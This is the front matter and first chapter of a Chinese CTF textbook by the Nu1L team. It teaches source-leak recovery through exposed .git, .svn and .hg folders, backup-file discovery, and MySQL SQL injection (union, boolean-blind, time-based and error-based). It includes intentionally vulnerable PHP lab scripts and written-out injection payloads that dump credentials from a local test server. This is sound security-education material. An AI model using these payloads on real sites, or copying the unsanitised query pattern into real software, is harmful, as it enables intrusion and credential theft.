
![](img/978-981-19-0336-6_CoverFigure.jpg)

Nu1L 团队，中国上海
ISBN 978-981-19-0335-9
电子书 ISBN 978-981-19-0336-6
[`doi.org/10.1007/978-981-19-0336-6`](https://doi.org/10.1007/978-981-19-0336-6)

与电子工业出版社联合出版

印刷版不在中国大陆销售。中国大陆客户请从以下渠道订购印刷版图书：电子工业出版社。

与电子工业出版社联合出版，北京，中华人民共和国

© 电子工业出版社 2022

本作品受版权保护。所有权利均由出版商独家且完全授权，无论涉及材料的全部还是部分，特别是转载、插图重用、朗诵、广播、在微缩胶片或任何其他物理方式上复制，以及信息存储和检索、电子改编、计算机软件，或通过目前已知或未来开发的类似或不同方法进行传输的权利。

本出版物中使用的一般性描述名称、注册名称、商标、服务标志等，即使没有具体声明，也不意味着这些名称不受相关保护性法律法规的约束，因此可以自由使用。

出版商、作者和编辑有理由相信，本书中的建议和信息在出版之日是真实和准确的。无论是出版商还是作者或编辑，均不对本文所含材料或可能存在的任何错误或遗漏提供任何明示或暗示的担保。出版商对已出版地图中的管辖权主张和机构隶属关系保持中立。

本施普林格印记由注册公司 Springer Nature Singapore Pte Ltd. 出版。

注册公司地址为：152 Beach Road, #21-01/04 Gateway East, Singapore 189721, Singapore

## 前言

2017 年，我们萌生了为 CTF 初学者写一本书的想法，但由于当时团队成员数量有限，这个想法被搁置了。到 2018 年底，我们的团队 Nu1L 已发展到近 40 名成员，写书的想法再次被点燃。在征询了许多团队成员并达成共识后，我们开始着手写作。

经过初步讨论，我们决定尽可能涵盖 CTF 竞赛的多个方面，因为我们希望这本书能成为一本面向 CTF 初学者的系统性教材。同时，为了避免这本书沦为一本只罗列专业知识的系统安全基础书，我们还在大量 CTF 相关技术之外，穿插了解题技巧和个人经验，以便读者能更好地融会贯通。

本书的目的是让更多人享受 CTF 竞赛，更好地理解 CTF 竞赛，并通过本书提升自身技术。

## 本书结构

本书分为两部分：线上 Jeopardy 模式 CTF 和 CTF 决赛。除了与 CTF 竞赛相关的内容，我们还与读者分享了一些真实世界的漏洞挖掘经验。

线上 Jeopardy 模式 CTF 部分包含十章，涵盖了 Web、PWN、逆向、APK、杂项、密码学、区块链和代码审计。这些章节覆盖了 CTF 竞赛的大部分题目类别，并配有相应的例题和解题思路，使读者能够全面理解和学习相关技术。同时，本书内容也可作为 CTF 竞赛期间的参考。

CTF 决赛部分包含两章，即 AWD 和渗透测试。AWD 章节深入介绍了相关技巧和流程分析；渗透章节更贴近现实世界，因此读者可以结合实际实践，从中获益。

## 说明

众所周知，CTF 涉及广泛的专业知识，因此 Nu1L 团队的 29 名成员为本书做出了贡献，每人负责撰写不同的章节。我在写作前已尽力进行标准化，但每个人的写作风格不尽相同，因此部分章节在风格上差异较大。

为本书贡献内容的 Nu1L 团队成员都是初次写作，因此无法保证本书面面俱到，但会尽可能详细地涵盖 CTF 竞赛的适当方面。本书主要面向 CTF 初学者，如果写得过于详细，每个部分都足以单独成书，因此我们也对各部分内容进行了筛选，以涵盖 CTF 的常见技术。例如，Web 章节中的 SQL 注入部分仅涵盖了 MySQL 下的注入场景，而未涉及 SQL Server、NoSQL 等。

希望读者能够理解。

## 关于 Nu1L 团队

Nu1L 是一个成立于 2015 年的 CTF 团队，其名称源自单词“NULL”。Nu1L 是中国顶尖的 CTF 团队之一，拥有超过 70 名成员，官方网站为 [`nu1l.com`](https://nu1l.com)。

Nu1L 参加了全球众多 CTF 竞赛并取得了优异成绩，例如，

*   DEFCON CHINA & BCTF2018 冠军
*   0CTF/TCTF 2018 决赛 本地排名第 1，全球排名第 4
*   连续 3 年在 LCTF&SCTF 中全球排名第 1
*   2019 XCTF 决赛冠军
*   DEFCON CTF 2021 决赛 第 7 名
*   N1CTF([`ctftime.org/ctf/240`](https://ctftime.org/ctf/240)) 国际 CTF 赛事主办方

部分团队成员是 Blackhat、HITCON、KCON 等安全会议的演讲者，并参与 PWN2OWN、GEEKPWN 等专业黑客竞赛。部分核心团队成员也为 Tea Deliverers 和 eee 团队工作。

## 致谢

由于 CTF 涉及众多专业知识，本书的筹备汇集了许多安全研究人员的文章以及一些已出版的书籍和研究成果。

感谢为本书做出贡献的 Nu1L 团队的 29 名成员。

最后，我要感谢所有多年来相信、支持和帮助 Nu1L 的人。

*   2020 年 8 月

© 作者，经 Springer Nature Singapore Pte Ltd. 独家许可。2022

Nu1L 团队
CTFer 手册
[`doi.org/10.1007/978-981-19-0336-6_1`](https://doi.org/10.1007/978-981-19-0336-6_1)

# 1. Web 入门

Nu1L 团队^(1  )(1)
Nu1L 团队，中国上海

Web 题目在传统 CTF 竞赛中随处可见。它们更容易上手，因为与 PWN 和逆向题目相比，它们不需要深入的操作系统知识和复杂的汇编指令。另一方面，与密码学和杂项题目相比，它们也不需要很强的编程能力。

本章将介绍 CTF 线上竞赛中一些常见的 Web 漏洞，并通过分析真实案例，为读者提供对 CTF 线上竞赛相对全面的概念。然而，Web 漏洞的分类非常复杂。读者在阅读本书时，最好能在互联网上学习相关知识，以达到最佳效果。

根据解题技术的频率和复杂度，我们将 Web 题目分为三个级别：入门、进阶和扩展。在本章中，我们将结合真实案例介绍每个级别的题目。读者可以了解不同漏洞在解题中的作用，逐步提升，成为专业人士。本章从“入门”级别开始，介绍解决 Web 题目最常见的三种技术：信息收集、SQL 注入攻击和任意文件读取攻击。



## 1.1 重要的“信息收集”

### 1.1.1 信息收集的重要性

古语有云：“知之为胜，不知为败。”信息收集在漏洞挖掘中扮演着至关重要的角色。在 CTF 在线竞赛中，信息收集涵盖的信息范围很广，例如备份文件、目录信息、横幅信息等。为了更快地发现漏洞，漏洞挖掘者需要熟悉如何收集这些信息，以及这些信息将如何提供帮助。幸运的是，现在有大量熟练的开源扫描脚本可用。在本节中，将介绍大多数信息收集技术，包括有用的开源工具或商业软件。

### 1.1.2 信息收集的分类

在接下来的小节中，我们将从三个方面讨论基本的信息收集技术：敏感目录泄露、敏感备份文件泄露和横幅识别泄露。

#### 1.1.2.1 敏感目录泄露

由于操作不规范，许多包含敏感信息的隐藏文件会留在目录中，以便远程和匿名访问。攻击者可以利用这些文件获取源代码和目录中所有文件名等重要信息。

1.  Git 泄露

【漏洞介绍】 Git 是一个主要的分布式编码版本控制系统，它会自动生成一个`.git`文件夹来保存分支信息。开发者经常忘记在生产环境中删除`.git`文件夹，这使得攻击者可以访问开发者提交的所有版本的源代码。攻击者可以更容易地发现网站漏洞或获取用户名/密码/电子邮件等敏感信息。

    (1) CTF 中的基本 Git 泄露

    **基本 Git 泄露：** 这种类型的泄露要求`.git`文件夹具有完整的文件结构，并且所有敏感信息都可以在最新的提交中找到。CTF 选手应该从`.git/HEAD`文件中获取最新的提交 ID，然后使用 git 的算法恢复存储在`.git/objects/`文件夹中的源代码文件，以执行利用过程。现在，许多工具可以自动从`.git`文件夹中爬取这些 git 对象并恢复它们。我们强烈推荐一个工具：[`​github.​com/​denny0223/​scrabble`](https://github.com/denny0223/scrabble)。它易于使用：`./scrabble http://example.com/`。

    在本地构建你的 Web 环境（当前目录是`/var/www/html/`，这是`Apache`的默认 Web 目录）。参见图 1.1。

    ![](img/506531_1_En_1_Fig1_HTML.png)

    图 1.1 构建过程

    运行该工具以获取源代码并获取 flag。参见图 1.2。

    ![](img/506531_1_En_1_Fig2_HTML.png)

    图 1.2 获取 flag

    (2) Git 回滚泄露

    作为版本控制系统，git 会跟踪提交更改。如果一个 CTF 挑战存在 git 泄露，flag 文件可能在几次提交后被删除或覆盖。最新的提交不包含任何敏感信息。幸运的是，git 在`.git`文件夹中保留了所有提交版本。我们可以使用`git reset`命令回滚到另一个版本。在本地构建你的环境，参见图 1.3。

    ![](img/506531_1_En_1_Fig3_HTML.png)

    图 1.3 构建过程

    要利用这种类型的泄露，我们首先使用`scrabble`工具爬取`.git`文件，然后我们可以使用`git reset --hard HEAD^`命令回滚到上一个版本。（注意：`HEAD`在 git 系统中代表当前/最新版本，上一个版本可以标记为`HEAD^`），参见图 1.4。

    ![](img/506531_1_En_1_Fig4_HTML.png)

    图 1.4 获取 flag

    除了使用`git reset`，一个更直接的方法来查看每次提交修改了哪些文件是使用`git log –stat`命令，然后使用`git diff HEAD commit-id`命令比较当前版本与其他版本之间的更改。

    (3) Git 分支

    每次提交后，git 会自动将它们放入一个称为“分支”的时间线中。git 允许多个分支将其工作与主开发分支分离，而不影响主分支。如果没有新分支，则默认只有一个分支，称为主分支。在大多数情况下，git 对象可以轻松地从主分支恢复。然而，我们正在寻找的 flag 或敏感文件可能不存在于主分支中。使用`git log`命令只能找到当前分支上的更改，因此我们需要切换到其他分支来恢复目标文件。

    现在，大多数旨在利用 git 泄露的工具不支持切换分支。需要手动操作。以 GitHacker ([`​github.​com/​WangYihang/​GitHacker`](https://github.com/WangYihang/GitHacker)) 为例。GitHacker 的使用非常简单：运行命令`python GitHacker.py http://targethost:targetport/.git/`。执行后，远程主机中的所有 git 文件会自动下载到本地文件夹中。进入文件夹并执行`git log --all`或`git branch -v`命令后，只显示主分支的信息。然而，执行`git reflog`命令后可以找到一些检出记录，如图 1.5 所示。

    ![](img/506531_1_En_1_Fig5_HTML.png)

    图 1.5 命令结果。

    如你所见，除了主分支外，还有一个秘密分支，但自动化工具只恢复了主分支的信息，因此你需要手动从秘密分支下载 head 信息并将其保存到`.git/refs/heads/secret`（执行命令`wget http://127.0.0.1:8000/.git/refs/heads/secret`）。恢复 head 信息后，我们可以重用 GitHacker 的部分代码来自动恢复分支。正如你在 GitHacker 的代码片段中看到的，它首先尽可能多地下载 git 对象文件，然后使用`git fsck`检查它们，并继续下载缺失的文件。这里你可以重用检查并恢复缺失文件的`fixmissing`函数。让我们删除调用主函数的脚本，并修改代码如下。

    ```python
    if __name__ == "__main__":
        # main()
        baseurl = complete_url('http://127.0.0.1:8000/.git/')
        temppath = repalce_bad_chars(get_prefix(baseurl))
        fixmissing(baseurl, temppath)
    ```

    做出更改后，重新执行`python GitHacker.py`命令，重新进入生成的文件夹，并运行`git log --all`或`branch -v`命令，就可以恢复秘密分支信息，在 git 日志中找到相应的提交哈希，执行`git diff HEAD b94c`命令，然后运行`git diff HEAD b94c`。捕获到一个 flag！参见图 1.6。

    ![](img/506531_1_En_1_Fig6_HTML.png)

    图 1.6 获取 flag

    (4) Git 泄露的其他利用方式

    除了恢复源代码的常见利用方式外，还可以检测到其他有用的信息。例如，`.git/config`文件夹可能包含`access_token`信息，允许访问用户的其他仓库。

2.  SVN 泄露

    SVN（subversion）是另一个源代码版本控制软件。管理员可能将 SVN 的隐藏项目文件夹暴露给公共服务（通常是 web 服务器）。黑客可以下载`.svn/entries`文件或`wc.db`文件来获取服务器源代码和其他信息。两个优秀的利用脚本：dvcs-ripper ([`​github.​com/​kost/​dvcs-ripper`](https://github.com/kost/dvcs-ripper)) 和 Seay-svn（Windows 源代码备份利用）。

3.  HG 泄露




当你初始化项目时，HG 会在当前文件夹中创建一个名为 `.hg` 的隐藏文件夹，其中包含代码快照或分支变更日志。以下是利用脚本：`dvcs-ripper`（[`github.com/kost/dvcs-ripper`](https://github.com/kost/dvcs-ripper)）。

1.  4.

    个人经验

读者可以基于现有工具进行二次开发，以满足自身需求。无论是像 `.git` 这样的隐藏文件夹，还是像网站管理平台这样的敏感后端文件夹，一个强大的目录（常见敏感文件/文件夹列表）是找到它们的关键。一个开源的 Web 目录扫描脚本：`dirsearch`（[`github.com/maurosoria/dirsearch`](https://github.com/maurosoria/dirsearch)），其中包含一个默认目录。

如果你在 CTF 挑战中访问 `.git` 文件夹时收到 403 HTTP 响应码，接下来的操作应该是访问 `.git/HEAD` 或 `.git/config` 文件。如果文件的相应内容显示出来，就意味着存在 git 泄露。在利用 SVN 泄露时，通常从 `entries` 目录中爬取源代码或敏感文件，但有时 `entries` 目录是空的。如果是这样，请注意 `wc.db` 文件是否存在，你可以通过 `wc.db` 中的校验和获取 `pristine` 文件夹中的敏感文件。

#### 1.1.2.2 敏感备份文件

通过一些敏感备份文件，我们可以获取单个文件的源代码或整个站点地图。

1.  1.

    gedit 备份文件

在 Linux 下，使用 `gedit` 编辑器保存后，会在当前目录创建一个后缀为“~”的文件，其内容是你刚刚编辑的文件内容。如果你刚刚保存的文件名为 `flag`，那么该文件名为 `flag~`，参见图 1.7。![](img/506531_1_En_1_Fig7_HTML.png)

图 1.7

获取源代码

1.  2.

    vim 备份文件

`vim` 是目前使用最广泛的 Linux 文本编辑器。当用户编辑文件并异常退出时（例如，通过 SSH 连接到服务器时，用户可能因网络速度不足在使用 `vim` 编辑文件时遇到命令行卡顿），会在当前目录生成一个备份文件，文件名格式如下..filename.swp 此文件用于备份缓冲区的内容，即退出时文件的内容，如图 1.8 所示。![](img/506531_1_En_1_Fig8_HTML.png)

图 1.8

结果

对于 SWP 备份文件，我们可以使用 `vim -r` 命令恢复文件内容。要创建一个测试演示案例，首先执行 `vim flag` 命令，然后直接关闭终端。当前目录将生成一个 `.flag.swp` 文件。要恢复 SWP 备份文件，首先在当前目录创建一个 `flag` 文件，然后使用命令 `vim -r flag`，你就可以获取意外退出时编辑的文件内容。参见图 1.9。![](img/506531_1_En_1_Fig9_HTML.png)

图 1.9

获取 flag

1.  3.

    常见文件

一些常见文件可能会泄露敏感信息，这些文件由专家总结并列在扫描脚本的目录文件中。以下是一些示例。

*   `robots.txt`：记录一些目录和 CMS 版本信息。

*   `readme.md`：记录 CMS 版本信息，有些甚至包含 Github 地址。

*   `www.zip/rar/tar.gz`：通常是网站的源代码。

1.  4.

    个人经验

一些挑战维护者在 CTF 在线比赛期间在线修改他们的挑战文件，由于 `vim` 的特性，会生成 SWP 备份文件。因此，选手可能会无意中获取源代码或敏感信息。

`vim` 在第一次异常退出时生成的备份文件格式为 `*.swp`，第二次退出可能得到 `*.swo`，第三次退出会生成 `*.swn`。官方 `vim` 手册也包含名为 `*.un.filename.swp` 格式的备份文件。

此外，在真实环境中，网站的备份通常可能是一个以域名（`google.zip`）或日期（`2021-7-1.zip`）命名的 zip 文件。

#### 1.1.2.3 横幅识别

在 CTF 在线比赛中，网站的横幅信息（一些基本的指纹信息）在解题中起着重要作用，选手通常可以从横幅信息中获得解题思路。例如，如果我们知道该网站是 Windows 服务器，我们可以根据 Windows 的特性以特定方式利用上传漏洞。以下是两种最常见的横幅识别方法。

1.  1.

    收集你的指纹数据库

GitHub 上有几个公开可用的 CMS 指纹，读者可以自行查找，还有一些知名的 Web 扫描器用于识别网站。

1.  2.

    使用现有工具

我们可以利用 `python-Wappalyzer`，这是一个 Python 库。示例代码如下。

```
$ pip install python-Wappalyzer
>>> from Wappalyzer import Wappalyzer, WebPage
>>> wappalyzer = Wappalyzer.latest()
>>> webpage = WebPage.new_from_url('http://example.com')
>>> wappalyzer.analyze(webpage)
set([u'EdgeCast'])
```

`apps.json` 文件包含数据目录中的规则，读者可以根据需要进行修改。

1.  3.

    个人经验

在对服务器进行横幅信息检测时，我们也可以尝试随意输入一些 URL，有时可以通过 404 错误页面和 302 重定向页面找到一些信息。例如，开启了调试选项的 ThinkPHP（一种 Web 应用）服务器会在错误页面上显示 ThinkPHP 版本。

## 1.2 CTF 中的 SQL 注入

在 Web 应用程序的开发过程中，许多开发者使用数据库来存储数据，以便快速更新内容。由于对用户输入缺乏严格的过滤，攻击者可能将可能的攻击载荷注入到 SQL 查询语句中，然后将这些查询语句传递给后端数据库执行，导致实际执行的语句与预期不一致。这种攻击被称为 SQL 注入攻击。

大多数应用程序将密码等数据放入数据库。SQL 注入攻击可以泄露系统中的敏感信息，使其成为进入 Web 系统的入门级漏洞。因此，大多数 CTF 竞赛将 SQL 注入作为一个挑战点，SQL 注入漏洞也是现实世界应用中最常见的漏洞之一。

本章介绍 SQL 注入的原理、利用、防御和绕过方法。鉴于篇幅限制以及 SQL 注入原理的相似性，仅涵盖比赛中针对 MySQL 数据库最常利用的注入攻击，不再详细介绍 Access、Microsoft SQL Server、NoSQL 等。读者需要具备一些 SQL 和 PHP 的基础知识才能阅读本章。

### 1.2.1 SQL 注入基础

SQL 注入是一种技术，开发者未对用户输入进行严格过滤，导致用户输入影响查询功能，最终导致数据库的原始信息泄露、修改甚至删除。本节使用简单的例子详细介绍 SQL 注入基础，包括数字型 SQL 注入、联合查询 SQL 注入、字符型 SQL 注入、基于布尔盲注的 SQL 注入、基于时间的 SQL 注入、基于报错的 SQL 注入、堆叠查询 SQL 注入以及其他注入类型对应的利用技术。

【测试环境】 Ubuntu 16.04（IP 地址：192.168.20.133），Apache，MySQL 5.7，PHP 7.2。

#### 1.2.1.1 数字型 SQL 注入与联合查询 SQL 注入




第一个示例的 PHP 代码片段（`sql1.php`）如下所示（代码介绍请参见注释）。

```php
<?php
// Connect to local MySQL with a test database.
$conn = mysqli_connect("127.0.0.1","root","root","test");

// Query the title and content fields of wp_news table, id is the user input value.
$res = mysqli_query($conn,"SELECT title, content FROM wp_news WHERE id=".$_GET['id']);

// Description: The code and commands are not case sensitive for SQL statements, the keywords are uppercase here for clarity.

// Converts the query results to an array.
$row = mysqli_fetch_array($res);

echo "<center>";
// Output the value of the title field in the results.
echo "<h1>". $row['title']."</h1>";
echo "<br>";
// Output the value of the content field in the result.
echo "<h1>". $row['content']."</h1>";
echo "</center>";
?>
```

数据库的表结构如图 1.10 所示。新闻表 `wp_news` 的内容如图 1.11 所示。用户表 `wp_user` 的内容如图 1.12 所示。

![](img/506531_1_En_1_Fig10_HTML.png)

图 1.10

表

![](img/506531_1_En_1_Fig11_HTML.png)

图 1.11

表 `wp_news` 的内容

![](img/506531_1_En_1_Fig12_HTML.png)

图 1.12

表 `wp_user` 的内容

本节的目标是通过更改 HTTP GET 方法中输入的 `id` 值，将新闻表查询转变为对管理员表（通常是管理员）的 `account` 和 `password` 列的查询（密码通常是哈希值，但此处为了演示，以明文 `this_is_the_admin_password` 显示）。管理员的账户和密码是 Web 系统的核心凭证，攻击者利用它们可以登录后台系统并控制整个 Web 系统。

结果如图 1.13 所示。

![](img/506531_1_En_1_Fig13_HTML.png)

图 1.13

结果

页面显示的结果与图 1.11 中新闻表 `wp_news` 的 `id=1` 的第一行相同。PHP 已将 GET 方法传递的 `id=1` 注入到之前的 SQL 查询语句中。原始查询语句如下。

```php
$res = mysqli_query($conn, "SELECT title, content FROM wp_news WHERE id=". $_GET['id']);
```

当从 `http://192.168.20.133/sql1.php?id=1` 收到请求时，`$_GET['id']` 被赋值为 1。最终传递给 MySQL 的查询语句如下。

```sql
SELECT title, content FROM wp_news WHERE id = 1
```

我们可以通过直接在 MySQL 中查询得到相同的结果，参见图 1.14。

![](img/506531_1_En_1_Fig14_HTML.png)

图 1.14

结果

当今互联网上大多数网站的内容都存储在数据库中，并通过用户传入的 `id` 等参数从数据库中查询相应的记录，然后在浏览器中显示，例如 [`​192.​168.​20.​133/​sql1.​php?​id=​2`](http://192.168.20.133/sql1.php?id=2) 中的“2”。结果如图 1.15 所示。

![](img/506531_1_En_1_Fig15_HTML.png)

图 1.15

结果

以下过程演示了使用用户输入的 `id` 参数进行 SQL 注入攻击。

访问链接 `http://192.168.20.133/sql1.php?id=2`，图 1.16 显示了图 1.11 中 `id=2` 的记录，然后访问链接 `http://192.168.20.133/sql1.php?id=3-1`，页面仍然显示 `id=2` 的记录。参见图 1.17。这种现象意味着 MySQL 计算了“3-1”表达式并得到 2，然后查询了 `id=2` 的记录。

![](img/506531_1_En_1_Fig16_HTML.png)

图 1.16

正常查询

![](img/506531_1_En_1_Fig17_HTML.png)

图 1.17

结果

从数字计算的行为来看，我们可以判断注入点是数字型 SQL 注入，如输入点 `$_GET['id']` 周围缺少引号所示（源代码也证明了这一点），然后我们可以直接输入 SQL 子查询来污染原始查询（结果参见图 1.18）。

```sql
SELECT title, content FROM wp_news WHERE id = 1 UNION SELECT user, pwd FROM wp_user
```

![](img/506531_1_En_1_Fig18_HTML.png)

图 1.18

结果

此 SQL 语句的目的是在 `id=1` 时查询新闻表对应行的 `title` 和 `content` 字段的数据，并联合查询用户表中所有 `user` 和 `pwd`（即账户密码字段）的内容。

访问 Web 应用程序时，我们应在 `id` 之后输入内容来访问链接：`http://192.168.20.133/sql1.php?id=1 union select user,pwd from wp_user`。结果如图 1.19 所示，其中“%20”是空格的 URL 编码结果。浏览器会自动对 URI 中的特殊字符进行 URL 编码，服务器在收到请求时会自动解码 URL。

![](img/506531_1_En_1_Fig19_HTML.png)

图 1.19

结果

然而，图 1.19 并未如预期显示用户和密码的内容。MySQL 确实查询出了两行，但 PHP 代码规定页面只显示一行，因此我们需要控制查询结果的第一行显示用户和密码。有几种方法可以实现，例如继续向原始查询注入 `limit 1,1`（显示查询结果的第二行，参见图 1.20）。`limit 1,1` 是一个限定条件，从第二行开始取一行记录。另一种方法是，我们可以指定 `id=-1` 或一个很大的值，使得图 1.18 中的第一行无法被查询到（参见图 1.21），从而只得到一行结果（参见图 1.22）。

![](img/506531_1_En_1_Fig20_HTML.png)

图 1.20

结果

![](img/506531_1_En_1_Fig21_HTML.png)

图 1.21

结果

![](img/506531_1_En_1_Fig22_HTML.png)

图 1.22

结果

通常，使用图 1.22 所示的方法来控制结果行。访问 `http://192.168.20.133/sql1.php?id=-1 union select user, pwd from wp_user`，结果如图 1.23 所示。

![](img/506531_1_En_1_Fig23_HTML.png)

图 1.23

结果

使用 `UNION` 语句向页面呈现数据的注入方法通常被称为 UNION（联合查询）注入。

既然在我们刚刚给出的示例中已经知道了数据库结构，那么在盲测中如何知道字段名 `pwd` 和表名 `wp_user` 呢？

MySQL 5.0 版本之后，默认自带一个数据库 `information_schema`，从中可以查询到 MySQL 的所有数据库名、表名和字段名。虽然这个数据库的引入方便了数据库信息的查询，但客观上也极大地便利了 SQL 注入的利用。



让我们从一个真实的注入案例开始。假设我们对目标数据库一无所知，首先应该做的是通过`id=3-1`和`id=2`的页面结果是否相同（即图 1.16 与图 1.17 一致）来判断是否存在数值型注入，然后使用联合查询找出数据库中所有其他表名。对应的注入过程是访问 URL `http://192.168.20.133/sql1.php?id=-1 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()`，结果如图 1.24 所示。

![](img/506531_1_En_1_Fig24_HTML.png)

图 1.24

结果

`table_name`列代表`information_schema`中记录的表名。`information_schema`中还有一个名为`table_schema`的数据库名字段。`database()`函数返回的是当前所选数据库的名称，而`group_concat()`是一个使用“,”将多行记录合并的函数。换句话说，这条语句可以联合查询当前数据库中的所有（实际上有特定长度限制）表名，并将它们合并到一个单元格中。图 1.24 和图 1.25 结果的一致性也证明了该语句的有效性。这样，你就可以得到一个名为`wp_user`的现有表。

![](img/506531_1_En_1_Fig25_HTML.png)

图 1.25

获取表

类似地，`columns`表及其字段名`column_name`可以帮助查询`wp_user`表的所有列名。访问`http://192.168.20.133/sql1.php?id=-1 union select 1, group_concat(column_name) from information_schema.columns where table_name = 'wp_user'`，你可以得到对应的列名，参见图 1.26。

![](img/506531_1_En_1_Fig26_HTML.png)

图 1.26

获取列

至此，第一个示例结束。数字型 SQL 注入的关键是找到用户输入点。然后通过加、减、乘、除等运算，可以判断 SQL 查询中输入参数是否被引号包裹，从而利用一些通用的攻击方法来获取数据库中的敏感信息。

#### 1.2.1.2 字符型 SQL 注入与布尔盲注

以下是对`sql1.php`源代码的简单修改，生成`sql2.php`，如下所示。

```php
<?php
$conn = mysqli_connect("127.0.0.1", "root", "root", "test");
$res = mysqli_query($conn, "SELECT title, content FROM wp_news WHERE id = '".$_GET['id']."'");
$row = mysqli_fetch_array($res);
echo "<center>";
echo "<h1>".$row['title']."</h1>";
echo "<br>";
echo "<h1>".$row['content']."</h1>";
echo "</center>";
?>
```

与`sql1.php`相比，它在 GET 参数输入周围加上了单引号，使其成为在 MySQL 中查询的字符串。

```sql
SELECT title, content FROM wp_news WHERE id = '1';
```

结果如图 1.27 所示。

![](img/506531_1_En_1_Fig27_HTML.png)

图 1.27

结果

在 MySQL 中，如果等号表达式两边的数据类型不一致，会发生强制类型转换。当数字与字符串数据比较时，字符串会被转换为数字，然后进行比较，如图 1.28 所示。字符串`1`等于数字 1；字符串`1a`被强制转换为`1`，等于`1`；字符串`a`被强制转换为`0`，因此等于`0`。

![](img/506531_1_En_1_Fig28_HTML.png)

图 1.28

结果

根据这一特性，很容易判断输入点是否为字符型，即是否被引号包裹（单引号或双引号，大多数情况下是单引号）。

访问`http://192.168.20.133/sql2.php?id=3-2`，结果如图 1.29 所示。页面为空，因此我们可以猜测这不是数值型注入，而可能是字符型注入。继续尝试访问`http://192.168.20.133/sql2.php?id=2a`，结果如图 1.30 所示，表明这确实是字符型注入。

![](img/506531_1_En_1_Fig29_HTML.png)

图 1.29

非数值型注入

![](img/506531_1_En_1_Fig30_HTML.png)

图 1.30

字符型注入

尝试使用单引号闭合前面的单引号，然后用`--%20`或`%23`注释掉语句的其余部分。注意输入必须是 URL 编码的，`%20`代表空格，`%23`代表`#`。

访问`http://192.168.20.133/sql2.php?id=2%27%23`，结果如图 1.31 所示。

![](img/506531_1_En_1_Fig31_HTML.png)

图 1.31.

结果

内容成功显示，此时 MySQL 语句如下。

```sql
SELECT title, content FROM wp_news WHERE id = '2'#'
```

输入的单引号闭合了前面的单引号，输入的`#`注释掉了原始查询的单引号。查询成功执行，接下来的步骤与第 1.2.1.1 节中的数值型注入一致，结果如图 1.32 所示。

![](img/506531_1_En_1_Fig32_HTML.png)

图 1.32

结果

当然，除了注释，你也可以使用单引号来闭合原始查询的引号，参见图 1.33。

![](img/506531_1_En_1_Fig33_HTML.png)

图 1.33

使用单引号闭合原始查询的引号

访问`http://192.168.20.133/sql2.php?id=1' and '1`，数据库查询语句如图 1.34 所示。

![](img/506531_1_En_1_Fig34_HTML.png)

图 1.34

结果

关键字`WHERE`后的语句代表`SELECT`操作的条件。以前面的案例为例，`id=1`是查询条件。这里，关键字`AND`代表需要满足两个条件：(1) `id=1`；(2) `'1'==true`。第二个条件总是满足的，因为字符串`'1'`被转换为`1`（等于 true）。数据库只需要查询`id=1`的行。

再看一下图 1.35 所示的语句：第一个条件仍然是`id=1`，第二个条件字符串`'a'`被强制转换为逻辑假，因此条件不满足，查询结果为空。当页面正常显示时，可以证明`AND`后的条件为真；当页面显示为空时，`AND`后的条件为假。虽然我们没有直接看到数据，但可以通过注入推断数据，这种技术被称为布尔盲注型 SQL 注入。

![](img/506531_1_En_1_Fig35_HTML.png)

图 1.35

结果

以下是关于布尔盲注型 SQL 注入的技术细节。例如，如果敏感数据只有一个字节，首先尝试猜测数据是否为`'a'`。如果是，页面将显示`id=1`（第一个条件）。否则，页面将为空。如果要猜测的字符是`'f'`，访问`http://192.168.20.133/sql2.php?id=1' and sensitive_data='a'`，猜测`'a'`，猜测失败，尝试`'b'`、`'c'`、`'d'`、`'e'`，都猜测失败，直到尝试`'f'`，你成功了，页面显示`id=1`。结果参见图 1.36。

![](img/506531_1_En_1_Fig36_HTML.png)

图 1.36

结果



当然，上述猜测过程太慢了。我们可以改变符号，使用“<”来按范围猜测字符。访问链接`http://192.168.20.133/sql2.php?id=1'`并使用`sensitive_data < 'n'`，可以快速得知正在猜测的字符的 ASCII 码小于字符'n'的 ASCII 码，然后使用二分查找算法继续猜测敏感字符。

上述案例仅在单字符条件下，但现实中数据库中的大多数数据并非单字符，那么在这种情况下我们如何获取数据的每一个字节呢？答案是使用 MySQL 自身的函数进行数据截取，例如`substring()`、`mid()`和`substr()`，参见图 1.37。

![图 1.37 结果](img/506531_1_En_1_Fig37_HTML.png)

布尔盲注型 SQL 注入的原理已在上文简要描述，现在让我们用它来获取 admin 的密码。在 MySQL 中查询（结果见图 1.38）。

```sql
SELECT concat(user, 0x7e, pwd) FROM wp_user
```

![图 1.38 结果](img/506531_1_En_1_Fig38_HTML.png)

然后截取数据的第一个字节（结果见图 1.39）。

```sql
SELECT MID((SELECT concat(user, 0x7e, pwd) FROM wp_user), 1, 1)
```

![图 1.39 结果](img/506531_1_En_1_Fig39_HTML.png)

因此，完整的利用 SQL 查询如下。

```sql
SELECT title, content FROM wp_news WHERE id = '1' AND(SELECT MID((SELECT concat(user, 0x7e, pwd) FROM wp_user), 1, 1)) = 'a'
```

访问`http://192.168.20.133/sql2.php?id=1' and(select mid((select concat(user,0x7e,pwd) from wp_user),1,1)) = 'a'%23`，结果如图 1.40 所示。要截取第二个字节，访问`http://192.168.20.133/sql2.php?id=1' and(select mid((select concat(user,0x7e,pwd) from wp_user),2,1))='d'%23`，结果与图 1.40 一致，表明第二个位置的字符是'd'。基于此方法，我们可以获取其他字节。

![图 1.40 结果](img/506531_1_En_1_Fig40_HTML.png)

盲注型 SQL 注入，通常通过页面响应的不同内容来获取敏感数据。在某些情况下，页面响应是静态的，因此需要通过其他方式来判断 SQL 注入的结果，例如时间延迟，如图 1.41 所示。通过修改`sleep()`函数的参数，我们可以使延迟更长，以确保延迟是由注入而非正常查询处理引起的。与盲注型 SQL 注入的即时结果不同，`sleep()`函数利用`IF`语句或`AND`/`OR`关键字的短路特性以及 SQL 查询执行的时间来判断 SQL 注入攻击的结果，这被称为时间盲注型注入。其攻击结构与布尔盲注型类似，因此此处不再提供具体示例。

![图 1.41 结果](img/506531_1_En_1_Fig41_HTML.png)

#### 1.2.1.3 报错型 SQL 注入

有时，为了方便开发者调试，一些网站会启用错误调试消息，示例代码片段见`sql3.php`。

```php
<?php
$conn = mysqli_connect("127.0.0.1", "root", "root", "test");
$res = mysqli_query($conn, "SELECT title, content FROM wp_news WHERE id = '".$_GET['id']."'") OR VAR_DUMP(mysqli_error($conn)); //显示错误
$row = mysqli_fetch_array($res);
echo "<center>";
echo "<h1>".$row['title']."</h1>";
echo "<br>";
echo "<h1>".$row['content']."</h1>";
echo "</center>";
?>
```

这种攻击类型被称为报错型 SQL 注入，因为 MySQL 在执行后会呈现错误消息，如图 1.42 所示。

